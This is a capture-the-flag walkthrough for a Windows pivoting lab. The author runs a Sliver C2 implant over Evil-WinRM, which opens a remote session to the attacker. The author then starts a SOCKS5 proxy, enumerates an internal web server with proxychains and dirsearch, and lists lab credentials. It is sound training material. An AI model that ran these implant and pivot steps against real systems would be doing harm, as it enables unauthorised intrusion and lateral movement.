# PivotSmarter (Easy)

Created by: Wallhid3r
Project: Hacksmarter 

### Connect to the Windows Server.

Initial access

```bash
Windows Server - Credentials
j.smith
HackSmarter123

```

## I’ve reached the ws.lab by evilwinrm

![image.png](image.png)

```bash

[*] Session 6a787205 RATIONAL_UNDERSTANDING - 10.1.202.16:49752 (EC2AMAZ-IIE0STR) - windows/amd64 - Fri, 18 Dec 2026 23:19:55 CET

sessions                     

 ID         Name                     Transport   Remote Address      Hostname          Username   Process (PID)                                Integrity   Operating System   Locale   Last Message   Health  
========== ======================== =========== =================== ================= ========== ============================================ =========== ================== ======== ============== =========
 6a787205   RATIONAL_UNDERSTANDING   mtls        10.1.202.16:49752   EC2AMAZ-IIE0STR   j.smith    C:\Users\j.smith\Desktop\update.exe (3364)   -           windows/amd64      en-US    4s ago         [ALIVE] 

[127.0.0.1] sliver > sessions -i 6a787205 

[*] Active session RATIONAL_UNDERSTANDING (6a787205)

[127.0.0.1] sliver (RATIONAL_UNDERSTANDING) > 

```

### Use the Windows Server as a pivot point to access the web server.

```bash
*Evil-WinRM* PS C:\Users\j.smith\Desktop> "C:/Users/j.smith/Desktop/update.exe"
C:/Users/j.smith/Desktop/update.exe
*Evil-WinRM* PS C:\Users\j.smith\Desktop> ./update.exe
*Evil-WinRM* PS C:\Users\j.smith\Desktop> 

```

```bash
[127.0.0.1] sliver (RATIONAL_UNDERSTANDING) > socks5 start

[*] Started SOCKS5 127.0.0.1 1081  
⚠️  In-band SOCKS proxies can be a little unstable depending on protocol

[127.0.0.1] sliver (RATIONAL_UNDERSTANDING) > 

```

Connection with webserver through socks5 proxy

```bash
┌──(kli㉿wallhid3r)-[~/hsm/pivot]
└─$ sudo proxychains -q curl http://10.1.77.77 -v
*   Trying 10.1.77.77:80...
* Established connection to 10.1.77.77 (10.1.77.77 port 80) from 127.0.0.1 port 35068 
> GET / HTTP/1.1
> Host: 10.1.77.77
> User-Agent: curl/8.24.0-rc2
> Accept: */*
 
```

```bash
──(kli㉿wallhid3r)-[~/hsm/pivot]
└─$ sudo proxychains -q dirsearch -u http://10.1.77.77

  _|. _ _  _  _  _ _|_    v0.4.4                                                                                                                                                                                                            
 (_||| _) (/_(_|| (_| )                                                                                                                                                                                                                     
                                                                                                                                                                                                                                            
Extensions: php, asp, aspx, jsp, html, htm | HTTP method: GET | Threads: 25 | Wordlist size: 12295

Target: http://10.1.77.77/

[23:24:59] Scanning:                                                                                                                                                                                                                        
[23:25:13] 403 -   275B - /.php                                             
[23:25:32] 200 -     0B - /auth.php                                         
[23:25:47] 200 -   10KB - /index.html                                       
[23:25:51] 200 -   423B - /login.html                                       
[23:26:03] 403 -   275B - /server-status                                    
[23:26:03] 403 -   275B - /server-status/                                   
                                                                             
Task Completed                                 

```

### Discover the login for the web server.

![image.png](image%201.png)

```bash
Web Server - Credentials

t.ramsbey
HackSmarter123321123
```

### Log in to demonstrate impact (and retrieve the flag).

![image.png](image%202.png)